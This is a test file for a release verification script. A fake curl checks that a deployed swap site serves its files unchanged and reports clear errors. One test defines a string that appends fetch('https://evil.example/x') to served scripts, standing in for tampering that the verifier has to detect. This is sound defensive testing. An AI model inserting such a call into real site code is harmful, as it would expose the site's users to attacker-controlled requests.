// scripts/release/verify-live.sh with a fake curl and fake resolvers on PATH:
// no network is touched. On a Mac where the real curl failed, every check said
// only "could not fetch" and the cause was thrown away (2>/dev/null). These
// tests pin that each failure now carries curl's own error line, its exit code
// and the HTTP code, and that a host that does not resolve stops the run with
// one reason.
import { afterAll, describe, expect, test } from 'vitest';
import { spawnSync } from 'node:child_process';
import { chmodSync, copyFileSync, cpSync, existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, symlinkSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { createHash } from 'node:crypto';
import { dirname, join } from 'node:path';
import { fileURLToPath } from 'node:url';
import { generateKeyPair } from '../../scripts/release/lib/status.ts';
import { patchStatusKeys } from '../../e2e/support/buildVariant.ts';
import { fixtureSeq, statusResponse, type StatusScenario } from '../../e2e/support/status.ts';

const REPO = join(dirname(fileURLToPath(import.meta.url)), '..', '..');
const TMP = mkdtempSync(join(tmpdir(), 'polkapool-vl-'));
afterAll(() => rmSync(TMP, { recursive: true, force: true }));
const sh = (cmd: string) => spawnSync('bash', ['-c', `command -v ${cmd}`], { encoding: 'utf8' }).stdout.trim();
const BASH = sh('bash');
const HOST = 'swap-testnet.polkadex.ee';

// What a real curl needs and nothing else: dig, dscacheutil and getent are
// supplied (or left out) by each test so the resolver choice is exercised.
const TOOLS = ['sed', 'grep', 'awk', 'cut', 'head', 'tail', 'tr', 'cmp', 'diff', 'mktemp', 'rm', 'sleep', 'cat', 'sort', 'uniq', 'sha256sum', 'shasum', 'dirname', 'wc', 'date', 'mkdir', 'env', 'uname', 'printf', 'expr', 'cp', 'ls'];
const FAKE_CURL = `#!${BASH}
OUT=""; HDR=""; WFMT=""; URL=""; F=0
echo "$*" >> "$FAKE/args"
while [ $# -gt 0 ]; do
  case "$1" in
    -o) OUT="$2"; shift ;;
    -D) HDR="$2"; shift ;;
    -w) WFMT="$2"; shift ;;
    -H) shift ;;
    --version) echo "curl 8.7.1 (fake)"; exit 0 ;;
    -*f*) F=1 ;;
    -*) ;;
    *) URL="$1" ;;
  esac
  shift
done
echo "$URL" >> "$FAKE/calls"
if [ -f "$FAKE/fail" ]; then
  while IFS='|' read -r pat rc msg; do
    case "$URL" in *"$pat"*)
      echo "$msg" >&2
      [ -n "$WFMT" ] && printf '000'
      exit "$rc" ;;
    esac
  done < "$FAKE/fail"
fi
P="\${URL#https://$HOST}"
# The problem report endpoint (DECISIONS 280): a GET is refused with 405 by the Worker.
if [ "$P" = "/api/feedback" ]; then
  CODE="$(cat "$FAKE/feedback-code" 2>/dev/null || echo 405)"
  [ -n "$HDR" ] && printf 'HTTP/2 %s\r\nallow: POST\r\ncache-control: no-store, max-age=0\r\n' "$CODE" > "$HDR"
  [ -n "$OUT" ] && [ "$OUT" != /dev/null ] && : > "$OUT"
  [ -n "$WFMT" ] && printf '%s' "$CODE"
  if [ "$F" = 1 ] && [ "$CODE" -ge 400 ]; then echo "curl: (22) The requested URL returned error: $CODE" >&2; exit 22; fi
  exit 0
fi
SLASH=0
case "$P" in
  /) FILE="$FAKE/site/index.html"; H="$FAKE/h-index" ;;
  /assets/does-not-exist*) FILE=""; H="$FAKE/h-miss" ;;
  /assets/*) FILE="$FAKE/site$P"; H="$FAKE/h-asset" ;;
  /og/*) FILE="$FAKE/site$P"; H="$FAKE/h-og" ;;
  /*/) FILE=""; H=""; SLASH=1 ;;
  /*.*) FILE="$FAKE/site$P"; H="$FAKE/h-index" ;;
  *) FILE="$FAKE/site$P"; H="$FAKE/h-share"; [ -f "$H" ] || H="$FAKE/h-index" ;;
esac
# A share address with a trailing slash: html_handling auto-trailing-slash answers 307 to the address without it.
if [ "$SLASH" = 1 ]; then
  CODE=307; [ -f "$FAKE/slash-404" ] && CODE=404
  [ -n "$HDR" ] && printf 'HTTP/2 %s\r\nlocation: %s\r\n' "$CODE" "\${P%/}" > "$HDR"
  [ -n "$WFMT" ] && printf '%s' "$CODE"
  if [ "$CODE" = 404 ] && [ "$F" = 1 ]; then echo "curl: (22) The requested URL returned error: 404" >&2; exit 22; fi
  exit 0
fi
CODE=200
[ -n "$FILE" ] && [ -f "$FILE" ] || CODE=404
[ "$P" = "/status.json" ] && [ "$CODE" = 200 ] && H="$FAKE/h-status"
# flaky: "pattern|N|404" or "pattern|N|<file under FAKE>": the first N requests for a matching URL
# see the old edge (not found, or that file); later ones see the real site.
if [ -f "$FAKE/flaky" ]; then
  while IFS='|' read -r pat cnt mode; do
    case "$URL" in *"$pat"*)
      c="$FAKE/cnt.$(printf %s "$pat" | tr -c 'A-Za-z0-9' _)"; k="$(cat "$c" 2>/dev/null || echo 0)"
      if [ "$k" -lt "$cnt" ]; then
        echo $((k + 1)) > "$c"; CODE=404; FILE=""
        [ "$mode" != 404 ] && { FILE="$FAKE/$mode"; CODE=200; }
      fi ;;
    esac
  done < "$FAKE/flaky"
fi
[ -n "$HDR" ] && { [ -f "$H" ] && cat "$H" > "$HDR" || : > "$HDR"; }
if [ "$CODE" = 200 ]; then
  [ -n "$OUT" ] && [ "$OUT" != /dev/null ] && cp "$FILE" "$OUT"
  [ -n "$WFMT" ] && printf '%s' "$CODE"
  exit 0
fi
[ -n "$WFMT" ] && printf '%s' "$CODE"
if [ "$F" = 1 ]; then echo "curl: (22) The requested URL returned error: $CODE" >&2; exit 22; fi
exit 0
`;

// Issue #187 (DECISIONS 285): every page names its preview image (og:image), which must answer 200 image/png.
const INDEX = '<!doctype html><meta property="og:image" content="https://swap-testnet.polkadex.ee/og/swap.png" /><script type="module" src="./assets/index-abc.js"></script>';
const SHARE_PAGE = '<!doctype html><meta property="og:image" content="https://swap-testnet.polkadex.ee/og/pool.png" /><script type="module" src="./assets/index-abc.js"></script>';
const VERSION = '{"commit": "abc1234"}\n';
// Every file of the release, as the manifest lists it (postbuild.mjs layout: workerFiles, then files).
const SITE: Record<string, string> = { '_headers': '/*\n  X-Frame-Options: DENY\n', 'assets/index-abc.js': 'x', 'assets/Pool-def.js': 'export const pool = 1;\n', 'index.html': INDEX, 'og/swap.png': 'PNG swap', 'version.json': VERSION };
// A share page (dist/pool.html, served at /pool) and its preview image.
const SHARE_SITE: Record<string, string> = { 'og/pool.png': 'PNG pool', 'pool.html': SHARE_PAGE };
const sha256 = (body: string) => createHash('sha256').update(body).digest('hex');
const entry = (path: string, body: string) => `    {\n      "path": "${path}",\n      "sha256": "${sha256(body)}",\n      "size": ${Buffer.byteLength(body)}\n    }`;
const manifestFor = (site: Record<string, string>) => `{\n  "filesDigest": "0123abcd",\n  "workerFiles": [\n${entry('worker/index.ts', 'w')}\n  ],\n  "workerDigest": "feed5678",\n  "files": [\n${Object.entries(site).sort(([a], [b]) => (a < b ? -1 : 1)).map(([p, b]) => entry(p, b)).join(',\n')}\n  ]\n}\n`;
const GOOD_INDEX_HEADERS = ["HTTP/2 200", "content-security-policy: default-src 'self'; frame-ancestors 'none'", 'x-frame-options: DENY', 'x-content-type-options: nosniff', 'referrer-policy: no-referrer', 'permissions-policy: camera=()', 'strict-transport-security: max-age=31536000', 'cache-control: no-cache', ''].join('\r\n');

// Exercise the same verifier as a clean release checkout. Only the public
// slots of these disposable copies receive the throwaway verification keys.
const pairs = [generateKeyPair(null), generateKeyPair(null), generateKeyPair(null)];
const signed = (scenario: StatusScenario, network: 'polkadex-testnet' | 'polkadex' = 'polkadex-testnet') => {
  const r = statusResponse(scenario, pairs.map(p => p.pem), network, Math.floor(Date.now() / 1000));
  if (r.kind !== 'file') throw new Error('expected a signed fixture');
  return r.text;
};
const valid = signed('valid');
type KeySetup = 'configured' | 'empty' | 'partial' | 'higherFloor';
symlinkSync(join(REPO, 'node_modules'), join(TMP, 'node_modules'));
copyFileSync(join(REPO, 'package.json'), join(TMP, 'package.json'));
function releaseSource(mode: KeySetup) {
  const src = join(TMP, mode);
  if (existsSync(src)) return src;
  cpSync(join(REPO, 'src'), src, { recursive: true });
  const slots = join(src, 'config/statusKeys.ts');
  const keys = pairs.map(p => p.publicKey);
  const configured = mode === 'empty' ? ['', '', ''] : mode === 'partial' ? [keys[0]!, '', ''] : keys;
  const text = patchStatusKeys(readFileSync(slots, 'utf8'), configured);
  writeFileSync(slots, text.replace(/^  polkadex: Object\.freeze\(\[.*?\] as const\),/m,
    `  polkadex: Object.freeze(['${configured.join("', '")}'] as const),`));
  if (mode === 'higherFloor') {
    const path = join(src, 'config/networks.ts');
    writeFileSync(path, readFileSync(path, 'utf8').replace(/minSeq: \d+,/, 'minSeq: ' + (fixtureSeq('polkadex-testnet') + 1) + ','));
  }
  return src;
}
interface Setup { daily?: boolean; keys?: KeySetup; mainnet?: boolean; share?: boolean; sharePage?: string; shareHeaders?: string; ogHeaders?: string; slash404?: boolean; site?: Record<string, string>; deployedStatus?: string; statusBody?: string; manifest?: string; missHeaders?: string; tmpdir?: string; brokenMktemp?: boolean; proxy?: string; resolvers?: Record<string, string>; fail?: string; noStatus?: boolean; remove?: string[]; noEntry?: boolean; liveVersion?: string; statusHeaders?: string; oldSiteStatus?: string; flaky?: string; stale?: Record<string, string>; sleepSeconds?: string; feedbackCode?: string }
let n = 0;
function run(setup: Setup = {}) {
  const dir = join(TMP, `r${++n}`);
  const bin = join(dir, 'bin'), fake = join(dir, 'fake'), repo = join(dir, 'repo');
  for (const d of [bin, join(fake, 'site/assets'), join(repo, 'scripts/release'), join(repo, 'dist')]) mkdirSync(d, { recursive: true });
  copyFileSync(join(REPO, 'scripts/release/verify-live.sh'), join(repo, 'scripts/release/verify-live.sh'));
  cpSync(join(REPO, 'scripts/release/lib'), join(repo, 'scripts/release/lib'), { recursive: true });
  for (const t of TOOLS) { const p = sh(t); if (p) symlinkSync(p, join(bin, t)); }
  const put = (name: string, body: string) => { writeFileSync(join(bin, name), body); chmodSync(join(bin, name), 0o755); };
  put('curl', FAKE_CURL);
  if (setup.daily) put('node', `#!${BASH}
[ "$1 $2 $3 $4 $5" = "--no-warnings --experimental-strip-types scripts/release/status-verify.mjs --network ${setup.mainnet ? 'polkadex' : 'polkadex-testnet'}" ] || exit 2
cmp "$6" "$FAKE/site/status.json" || exit 2
grep -q 'verified fixture' "$6" || { echo "ERROR: signature rejected" >&2; exit 1; }
echo "release verifier read served bytes"
`);
  else symlinkSync(process.execPath, join(bin, 'node'));
  symlinkSync(releaseSource(setup.keys ?? 'configured'), join(repo, 'src'));
  copyFileSync(join(REPO, 'scripts/release/status-verify.mjs'), join(repo, 'scripts/release/status-verify.mjs'));
  if (setup.brokenMktemp) { rmSync(join(bin, 'mktemp')); put('mktemp', 'echo "mktemp: mkstemp failed: Permission denied" >&2; exit 1'); }
  for (const [name, body] of Object.entries(setup.resolvers ?? {})) put(name, `#!${BASH}\n${body}\n`);
  // A mainnet run (bash verify-live.sh mainnet) serves the same files from swap.polkadex.ee.
  const host = setup.mainnet ? 'swap.polkadex.ee' : HOST;
  const onHost = (body: string) => body.replaceAll(`https://${HOST}/`, `https://${host}/`);
  const release = Object.fromEntries(Object.entries({ ...SITE, ...(setup.share ? { ...SHARE_SITE, ...(setup.sharePage ? { 'pool.html': setup.sharePage } : {}) } : {}) }).map(([p, b]) => [p, onHost(b)]));
  for (const d of [repo, join(fake, 'site')]) {
    writeFileSync(join(d, d === repo ? 'dist/index.html' : 'index.html'), onHost(INDEX));
    writeFileSync(join(d, d === repo ? 'dist/version.json' : 'version.json'), VERSION);
    writeFileSync(join(d, d === repo ? 'dist/release-manifest.json' : 'release-manifest.json'), setup.manifest ?? manifestFor(release));
  }
  // The share pages of the release, as built (verify-live reads their og:image from dist).
  for (const [p, body] of Object.entries(release)) if (/^[a-z]+\.html$/.test(p) && p !== 'index.html') writeFileSync(join(repo, 'dist', p), body);
  // The served copy of every release file (Cloudflare consumes _headers and does not serve it; a share page
  // dist/pool.html is served at /pool by html_handling auto-trailing-slash).
  for (const [p, body] of Object.entries({ ...release, ...setup.site })) {
    if (p === '_headers' || p === 'index.html' || p === 'version.json') continue;
    const served = join(fake, 'site', /^[a-z]+\.html$/.test(p) ? p.slice(0, -5) : p);
    mkdirSync(dirname(served), { recursive: true });
    writeFileSync(served, body);
  }
  if (setup.deployedStatus !== undefined) { mkdirSync(join(repo, '.deploy/history'), { recursive: true }); writeFileSync(join(repo, '.deploy/history/testnet-status.json'), setup.deployedStatus); }
  if (setup.oldSiteStatus) { mkdirSync(join(repo, '.deploy/site'), { recursive: true }); writeFileSync(join(repo, '.deploy/site/status.json'), setup.oldSiteStatus); }
  if (setup.liveVersion !== undefined) writeFileSync(join(fake, 'site/version.json'), setup.liveVersion);
  if (setup.noEntry) writeFileSync(join(repo, 'dist/index.html'), '<!doctype html>'), writeFileSync(join(fake, 'site/index.html'), '<!doctype html>');
  writeFileSync(join(fake, 'h-index'), GOOD_INDEX_HEADERS);
  writeFileSync(join(fake, 'h-asset'), 'HTTP/2 200\r\ncache-control: public, max-age=31536000, immutable\r\n');
  writeFileSync(join(fake, 'h-og'), setup.ogHeaders ?? 'HTTP/2 200\r\ncontent-type: image/png\r\ncache-control: no-cache\r\n');
  if (setup.shareHeaders !== undefined) writeFileSync(join(fake, 'h-share'), setup.shareHeaders);
  if (setup.slash404) writeFileSync(join(fake, 'slash-404'), '');
  writeFileSync(join(fake, 'h-miss'), setup.missHeaders ?? 'HTTP/2 404\r\ncache-control: no-store, max-age=0\r\ncontent-type: text/plain; charset=utf-8\r\n');
  writeFileSync(join(fake, 'h-status'), setup.statusHeaders ?? 'HTTP/2 200\r\naccess-control-allow-origin: *\r\ncache-control: no-store, max-age=0\r\ncontent-type: application/json\r\n');
  if (!setup.noStatus) writeFileSync(join(fake, 'site/status.json'), setup.statusBody ?? (setup.mainnet ? signed('valid', 'polkadex') : valid));
  for (const f of setup.remove ?? []) rmSync(join(fake, 'site', f));
  if (setup.fail) writeFileSync(join(fake, 'fail'), setup.fail);
  if (setup.feedbackCode) writeFileSync(join(fake, 'feedback-code'), setup.feedbackCode);
  if (setup.flaky) writeFileSync(join(fake, 'flaky'), setup.flaky);
  for (const [f, body] of Object.entries(setup.stale ?? {})) writeFileSync(join(fake, f), body);
  if (setup.sleepSeconds) { rmSync(join(bin, 'sleep')); put('sleep', `#!${BASH}\necho "$1" >> "$FAKE/sleeps"\n`); }
  const r = spawnSync(BASH, [join(repo, 'scripts/release/verify-live.sh'), setup.mainnet ? 'mainnet' : 'testnet', ...(setup.daily ? ['--daily', repo] : [])], {
    encoding: 'utf8', env: { PATH: bin, FAKE: fake, HOST: host, TMPDIR: setup.tmpdir ?? dir, VERIFY_LIVE_RETRY_SLEEP: setup.sleepSeconds ?? '0', ...(setup.proxy ? { https_proxy: setup.proxy } : {}) },
  });
  return { code: r.status ?? -1, out: `${r.stdout}${r.stderr}`, calls: existsSync(join(fake, 'calls')) ? readFileSync(join(fake, 'calls'), 'utf8') : '',
    args: existsSync(join(fake, 'args')) ? readFileSync(join(fake, 'args'), 'utf8') : '', sleeps: existsSync(join(fake, 'sleeps')) ? readFileSync(join(fake, 'sleeps'), 'utf8').split('\n').filter(Boolean).map(Number) : [] as number[] };
}
const DIG_OK = { dig: 'printf "%s\\n" "swap-testnet.polkadex.ee.cdn.example." "104.21.9.9" "2606:4700::6810:1"' };

describe('verify-live.sh: the not-found Worker', () => {
  test('a matching manifest names the filesDigest and the Worker source digest it covers', () => {
    const r = run({ resolvers: DIG_OK });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/OK   verify-live: release-manifest\.json matches \(filesDigest 0123abcd, which covers the not-found Worker source, digest feed5678\)/);
  });
});

describe('verify-live.sh: the problem report endpoint (DECISIONS 280)', () => {
  test('a GET of /api/feedback answered 405 by the Worker is OK; it is asked once, with GET only, and no report is ever sent', () => {
    const r = run({ resolvers: DIG_OK });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/OK   verify-live: \/api\/feedback answers a GET with 405 \(the Worker handles it; no report was sent\)/);
    const asks = r.args.split('\n').filter((l) => l.includes('/api/feedback'));
    expect(asks).toHaveLength(1);
    expect(asks[0]).not.toMatch(/(^|\s)(-X|--request|-d|--data[a-z-]*|-F|--form|-T|--upload-file|--json)(\s|$)|POST/);
  });
  test.each([
    ['404', 'the endpoint is missing: the Worker did not handle it (run_worker_first in wrangler.jsonc, or an older Worker)'],
    ['200', 'want 405'],
    ['503', 'want 405'],
  ])('a GET answered %s is a FAIL that says what was expected', (code, text) => {
    const r = run({ resolvers: DIG_OK, feedbackCode: code });
    expect(r.code).toBe(1);
    const line = r.out.split('\n').find((l) => l.startsWith('FAIL verify-live: /api/feedback'));
    expect(line, r.out).toContain(`answered HTTP ${code}`);
    expect(line).toContain(text);
  });
  test('no answer at all names curl\'s own error', () => {
    const r = run({ resolvers: DIG_OK, fail: '/api/feedback|7|curl: (7) Failed to connect\n' });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: \/api\/feedback answered nothing \(curl exit 7, HTTP 000: curl: \(7\) Failed to connect\)/);
  });
});

describe('verify-live.sh: resolution diagnostics', () => {
  test('prints the resolved addresses once, before the checks, and a clean run still passes', () => {
    const r = run({ resolvers: DIG_OK });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/verify-live: .*swap-testnet\.polkadex\.ee resolves to \(dig\): 104\.21\.9\.9 2606:4700::6810:1/);
    expect(r.out.indexOf('resolves to')).toBeLessThan(r.out.indexOf('OK   verify-live: version.json matches'));
    expect(r.out).not.toMatch(/cdn\.example/);
    expect(r.out).toMatch(/OK   verify-live: swap-testnet\.polkadex\.ee serves this release unchanged/);
  });
  test('no address from any resolver: one plain reason, exit 1, nothing fetched, no misleading per-check failures', () => {
    const r = run({ resolvers: { dig: 'exit 0', dscacheutil: 'exit 0', getent: 'exit 2' } });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: swap-testnet\.polkadex\.ee does not resolve to any address on this machine \(tried: dig, dscacheutil, getent\)/);
    expect(r.out.match(/FAIL/g)).toHaveLength(1);
    expect(r.out).not.toMatch(/could not fetch|answered 000/);
    expect(r.calls).toBe('');
  });
  test('a name that does not resolve locally is not fatal when a proxy variable is set (the proxy resolves it); only the variable name is printed, never its value', () => {
    const r = run({ resolvers: { dig: 'exit 0' }, proxy: 'http://user:secret@proxy.example:3128' });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/does not resolve on this machine \(tried: dig\), but https_proxy is set, so curl may reach it through the proxy/);
    expect(r.out).not.toMatch(/secret|proxy\.example/);
    expect(r.calls).not.toBe('');
  });
  test('without dig it reads the macOS dscacheutil format (ip_address and ipv6_address lines)', () => {
    const r = run({ resolvers: { dscacheutil: 'printf "name: swap-testnet.polkadex.ee\\nip_address: 104.21.9.9\\n\\nname: swap-testnet.polkadex.ee\\nipv6_address: 2606:4700::6810:1\\n"' } });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/resolves to \(dscacheutil\): 104\.21\.9\.9 2606:4700::6810:1/);
  });
  test('without dig or dscacheutil it uses getent', () => {
    const r = run({ resolvers: { getent: 'printf "104.21.9.9      STREAM %s\\n104.21.9.9      DGRAM\\n" "$2"' } });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/resolves to \(getent\): 104\.21\.9\.9$/m);
  });
  test('dig finding nothing is not the last word: the system resolver (dscacheutil) can still answer, as with split DNS on a Mac', () => {
    const r = run({ resolvers: { dig: 'exit 0', dscacheutil: 'printf "name: x\\nip_address: 104.21.9.9\\n"' } });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/dig: no address/);
    expect(r.out).toMatch(/resolves to \(dscacheutil\): 104\.21\.9\.9/);
  });
  test('no resolver tool at all: says so and still runs the checks', () => {
    const r = run();
    expect(r.out).toMatch(/no resolver tool found \(dig, dscacheutil, getent\)/);
    expect(r.code, r.out).toBe(0);
  });
});

describe('verify-live.sh: a different release is live', () => {
  const OLD = '{"commit": "77269a8"}\n';
  test('prints ONE clear line naming both commits and stops with exit 1, instead of blaming Cloudflare for the index, assets and 404', () => {
    const r = run({ resolvers: DIG_OK, liveVersion: OLD });
    expect(r.code).toBe(1);
    const fails = r.out.split('\n').filter((l) => l.startsWith('FAIL verify-live:'));
    expect(fails).toEqual(['FAIL verify-live: live release 77269a8, this checkout built abc1234: the deploy did not happen, another release is live, or it has not propagated yet: run `bash scripts/release/verify-live.sh <env>` again in a minute']);
    expect(r.out).not.toMatch(/Cloudflare is changing|problem\(s\)|OK   verify-live/);
    expect(r.calls.split('\n').filter(Boolean).every((u) => u.endsWith('/version.json'))).toBe(true);
  });
  test('the six tries are still made first (a new release can take a moment to appear), then it stops', () => {
    const r = run({ resolvers: DIG_OK, liveVersion: OLD });
    expect(r.calls.split('\n').filter((l) => l.endsWith('/version.json'))).toHaveLength(6);
  });
  test('matching versions behave exactly as before', () => {
    const r = run({ resolvers: DIG_OK });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/OK   verify-live: version\.json matches \(abc1234\)/);
  });
  test('a live version.json that cannot be fetched is still the old transport message, not a commit comparison', () => {
    const r = run({ resolvers: DIG_OK, fail: 'version.json|35|curl: (35) boom\n' });
    expect(r.out).toMatch(/version\.json does not match dist\/version\.json after 6 tries.*curl exit 35/);
    expect(r.out).not.toMatch(/live release/);
  });
});

describe('verify-live.sh: every failure says what curl said', () => {
  const all = 'swap-testnet.polkadex.ee|35|curl: (35) LibreSSL SSL_connect: SSL_ERROR_SYSCALL in connection to swap-testnet.polkadex.ee:443 \n';
  test('a transport error on every request names curl\'s error line, its exit code and HTTP 000 on each check', () => {
    const r = run({ resolvers: DIG_OK, fail: all });
    expect(r.code).toBe(1);
    const lines = r.out.split('\n').filter((l) => l.startsWith('FAIL verify-live:'));
    for (const what of ['version.json does not match', 'release-manifest.json served differs', 'could not fetch https://swap-testnet.polkadex.ee/', 'could not fetch the entry script assets/index-abc.js', 'answered nothing for /assets/does-not-exist']) {
      const l = lines.find((x) => x.includes(what));
      expect(l, `${what}\n${r.out}`).toBeDefined();
      expect(l).toMatch(/curl exit 35, HTTP 000: curl: \(35\) LibreSSL SSL_connect: SSL_ERROR_SYSCALL in connection to swap-testnet\.polkadex\.ee:443/);
    }
    expect(lines.find(line => line.startsWith('FAIL verify-live: status.json'))).toMatch(/no signed status\.json is served.*curl exit 35, HTTP 000/);
    expect(r.out).not.toMatch(/answered 000/);
  });
  test('an HTTP error says the status code as well as the exit code', () => {
    const r = run({ resolvers: DIG_OK, remove: ['release-manifest.json', 'assets/index-abc.js'] });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: release-manifest\.json served differs from dist or is missing \(curl exit 22, HTTP 404: curl: \(22\) The requested URL returned error: 404\)/);
    expect(r.out).toMatch(/FAIL verify-live: could not fetch the entry script assets\/index-abc\.js \(curl exit 22, HTTP 404: /);
  });
  test('a transport failure on one request only is reported for that request', () => {
    const r = run({ resolvers: DIG_OK, fail: 'release-manifest.json|22|curl: (22) The requested URL returned error: 503\n' });
    expect(r.out).toMatch(/FAIL verify-live: release-manifest\.json served differs from dist or is missing \(curl exit 22, HTTP 000: curl: \(22\) The requested URL returned error: 503\)/);
    expect(r.out.match(/FAIL verify-live: (?!1 problem|the same content problems)/g)).toHaveLength(1);
  });
  test('a dist/index.html with no entry script is named as that, not as a fetch failure', () => {
    const r = run({ resolvers: DIG_OK, noEntry: true });
    expect(r.out).toMatch(/FAIL verify-live: dist\/index\.html names no entry script/);
    expect(r.out).not.toMatch(/could not fetch the entry script/);
  });
  test('the retry pause can be shortened (VERIFY_LIVE_RETRY_SLEEP) and the six tries are all made', () => {
    const r = run({ resolvers: DIG_OK, fail: 'version.json|6|curl: (6) Could not resolve host: swap-testnet.polkadex.ee\n' });
    expect(r.calls.split('\n').filter((l) => l.endsWith('/version.json'))).toHaveLength(6);
    expect(r.out).toMatch(/version\.json does not match dist\/version\.json after 6 tries.*curl exit 6, HTTP 000: curl: \(6\) Could not resolve host/);
  });
});

describe('verify-live.sh: a TMPDIR that points nowhere (seen on a Mac)', () => {
  test('a missing TMPDIR is named once and /tmp is used; every check runs and passes, none says "could not fetch"', () => {
    const r = run({ resolvers: DIG_OK, tmpdir: join(TMP, 'no-such-dir') });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toContain(`     verify-live: TMPDIR (${join(TMP, 'no-such-dir')}) is not a writable directory; using /tmp instead`);
    expect(r.out).not.toMatch(/could not fetch|answered 000|FAIL/);
    expect(r.out).toMatch(/OK   verify-live: swap-testnet\.polkadex\.ee serves this release unchanged/);
  });
  test('when no temporary directory can be made at all: one FAIL naming TMPDIR, nothing fetched', () => {
    const r = run({ resolvers: DIG_OK, tmpdir: join(TMP, 'no-such-dir'), brokenMktemp: true });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: could not create a temporary dir under \/tmp \(TMPDIR is .*no-such-dir\)\. Set TMPDIR to a writable directory/);
    expect(r.out.match(/FAIL/g)).toHaveLength(1);
    expect(r.calls).toBe('');
  });
});

describe('verify-live.sh: a missing file is a 404 that no browser keeps', () => {
  test('a 404 with no-store passes and says the not-found Worker answered it', () => {
    const r = run({ resolvers: DIG_OK });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/OK   verify-live: a missing asset is a 404 with Cache-Control no-store \(the not-found Worker answered\)/);
  });
  test('the live finding: a 404 under the /assets/* immutable rule is named as cacheable, with the cause and the fix, never "answered 404 (want 404)"', () => {
    const r = run({ resolvers: DIG_OK, missHeaders: 'HTTP/2 404\r\ncache-control: public, max-age=31536000, immutable\r\n' });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: \/assets\/does-not-exist-\d+\.js is a 404 that browsers may keep \(cache-control: public, max-age=31536000, immutable\); want no-store\. The not-found Worker \(worker\/index\.ts, wrangler\.jsonc "main"\) did not answer it/);
    expect(r.out).not.toMatch(/answered 404 \(want 404\)/);
  });
  test('a 404 with no Cache-Control at all, or with no-cache, is also cacheable', () => {
    for (const h of ['HTTP/2 404\r\n', 'HTTP/2 404\r\ncache-control: no-cache\r\n']) {
      const r = run({ resolvers: DIG_OK, missHeaders: h });
      expect(r.code, h).toBe(1);
      expect(r.out).toMatch(/is a 404 that browsers may keep \((cache-control: no-cache|no Cache-Control header)\); want no-store/);
    }
  });
});

describe('verify-live.sh: every served release file is compared (audit REL-2)', () => {
  const evil = '\nfetch("https://evil.example/x");\n';
  test('a clean run hashes every file the manifest lists, except _headers which Cloudflare does not serve', () => {
    const r = run({ resolvers: DIG_OK });
    expect(r.code, r.out).toBe(0);
    expect(r.out).toMatch(/OK   verify-live: all 5 files in the release manifest are served byte-identical/);
    expect(r.calls).toMatch(/\/assets\/Pool-def\.js$/m); expect(r.calls).not.toMatch(/_headers/);
  });
  test('one changed byte in a chunk that is not the entry script fails, naming the file', () => {
    const r = run({ resolvers: DIG_OK, site: { 'assets/Pool-def.js': 'export const pool = 2;\n' } });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: assets\/Pool-def\.js served differs from the release manifest \(sha256 [0-9a-f]{64}, want [0-9a-f]{64}\)/);
    expect(r.out).not.toMatch(/serves this release unchanged/);
  });
  test('the audit proof: every script file changed while index.html, version.json and the manifest match', () => {
    const r = run({ resolvers: DIG_OK, site: { 'assets/index-abc.js': `x${evil}`, 'assets/Pool-def.js': `${SITE['assets/Pool-def.js']}${evil}` } });
    expect(r.code).toBe(1);
    for (const f of ['assets/index-abc.js', 'assets/Pool-def.js']) expect(r.out).toContain(`FAIL verify-live: ${f} served differs from the release manifest`);
  });
  test('a manifest file that is not served fails with what curl said', () => {
    const r = run({ resolvers: DIG_OK, remove: ['assets/Pool-def.js'] });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: could not fetch assets\/Pool-def\.js listed in the release manifest \(curl exit 22, HTTP 404: /);
  });
  test('a manifest that lists no files cannot vouch for anything and fails', () => {
    const r = run({ resolvers: DIG_OK, manifest: '{"filesDigest": "0123abcd",\n  "workerDigest": "feed5678",\n  "workerFiles": []}\n' });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: dist\/release-manifest\.json lists no files to compare/);
  });
});

describe('verify-live.sh: the status file comes from KV through the site (audit REL-2, REL-7)', () => {
  // The Worker serves /status.json from the STATUS KV namespace. The file this
  // Mac last published (status-publish.sh keeps it in .deploy/history) is what
  // the site must serve; a deploy no longer uploads one (.deploy/site is ignored).
  const STATUS = valid;
  test('published from this Mac (.deploy/history/testnet-status.json) but not served: FAIL, never an info line', () => {
    const r = run({ resolvers: DIG_OK, deployedStatus: STATUS, noStatus: true });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: status\.json was published from this Mac \(\.deploy\/history\/testnet-status\.json\) but is not served/);
    expect(r.out).not.toMatch(/no signed status\.json is served/);
  });
  test('published but served without signatures: FAIL', () => {
    const r = run({ resolvers: DIG_OK, deployedStatus: STATUS, statusBody: '<!doctype html>' });
    expect(r.code).toBe(1);
    expect(r.out).toMatch(/FAIL verify-live: status\.json was published from this Mac .* but is not served/);
  });
  test('published and served identical: OK, and it says the file comes from KV', () => {
    const r = run({ resolvers: DIG_OK, deployedStatus: STATUS });
    expect(r.code, r.out).toBe(0); expect(r.out).toMatch(/OK   verify-live: status\.json served from KV, identical to the file this Mac last published/);
  });
  // The verifier accepts the old signed format, including expiresAt.
  test('a file signed before the change (its body has expiresAt), published and served identical: OK', () => {
    const legacy = signed('legacyExpired');
    const r = run({ resolvers: DIG_OK, deployedStatus: legacy, statusBody: legacy });
    expect(r.code, r.out).toBe(0); expect(r.out).toMatch(/OK   verify-live: status\.json served from KV, identical to the file this Mac last published/);
  });
